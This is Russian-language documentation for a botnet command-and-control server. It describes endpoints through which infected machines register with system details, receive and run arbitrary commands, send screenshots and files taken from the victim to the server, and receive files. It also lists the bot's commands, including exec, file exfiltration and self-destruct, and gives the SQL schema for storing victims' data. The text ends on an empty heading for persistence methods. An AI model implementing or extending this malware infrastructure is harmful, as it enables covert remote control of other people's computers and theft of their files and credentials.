Документация

#Api


#### GET /api/v1/register/:name/:information

> Когда бот приходит в первый раз он регистрируется


Parameters 
* name - уникальное имя зараженной машины
* information - данные о машине в кодировке Base64 (вывод команд whoami, ipconfig)


Response
* "token":"uuid"

***


#### GET /api/v1/get_command/:uuid

> Бот получает команду


Parameters 
* uuid - уникальный токен для машины


Response
* "commmand":"команда"


***

#### GET /api/v1/idle/:uuid

> Отстут бота о том что он жив


Parameters 
* uuid - уникальный токен для машины


Response
* "status":"ok"

***

#### POST /api/v1/download/:uuid

> Заливка файла скаченного с зараженной машины


Parameters 
* uuid - уникальный токен для машины
* data (POST) - файл в base64

Response
* "status":"ok"

***

#### GET /api/v1/download/:uuid

> Загрузка файла на машину


Parameters 
* uuid - уникальный токен для машины

Response
* "data":"файл в base64"

***

#### POST /api/v1/output_command/:uuid

> Результат выполнения команды на зараженной машине


Parameters 
* uuid - уникальный токен для машины
* output (POST) - результат выполнения команды
* command (POST) - команда

Response
* "status":"ok"

***

#Возможные типы команд

* idle - совершать отстук на /api/v1/idle/:uuid 
* exec "CMD" - выполнить CMD и отправить результат на /api/v1/output_command/:uuid
* download "FILE" - прочитать FILE и отправить его содержимое на /api/v1/download/:uuid
* upload - скачать файл с /api/v1/upload/:uuid и записать на диск
* screenshot - сделать скриншот и отправить на /api/v1/screenshot/:uuid
* destroy - самоуничтожение

#Database

```
drop table if exists users;
create table users(
    uuid varchar(32) primary key ,
    ip text ,
    name text,
    command text,
    status boolean,
    time datetime,
    information text
);

drop table if exists output;
create table output(
    command_uuid varchar(32) primary key,
    uuid varchar(32),
    output text
);

drop table if exists screenshots;
create table screenshots(
    screen_uuid varchar(32) primary key,
    uuid varchar(32),
    screen text
);

drop table if exists download;
create table download(
    download_uuid varchar(32) primary key,
    uuid varchar(32),
    download_base64_data text
);

drop table if exists upload;
create table upload(
    upload_base64_data text,
    uuid varchar (32),
    foreign key(uuid) references users(uuid)
);
```
#Frontend
Способы закрепления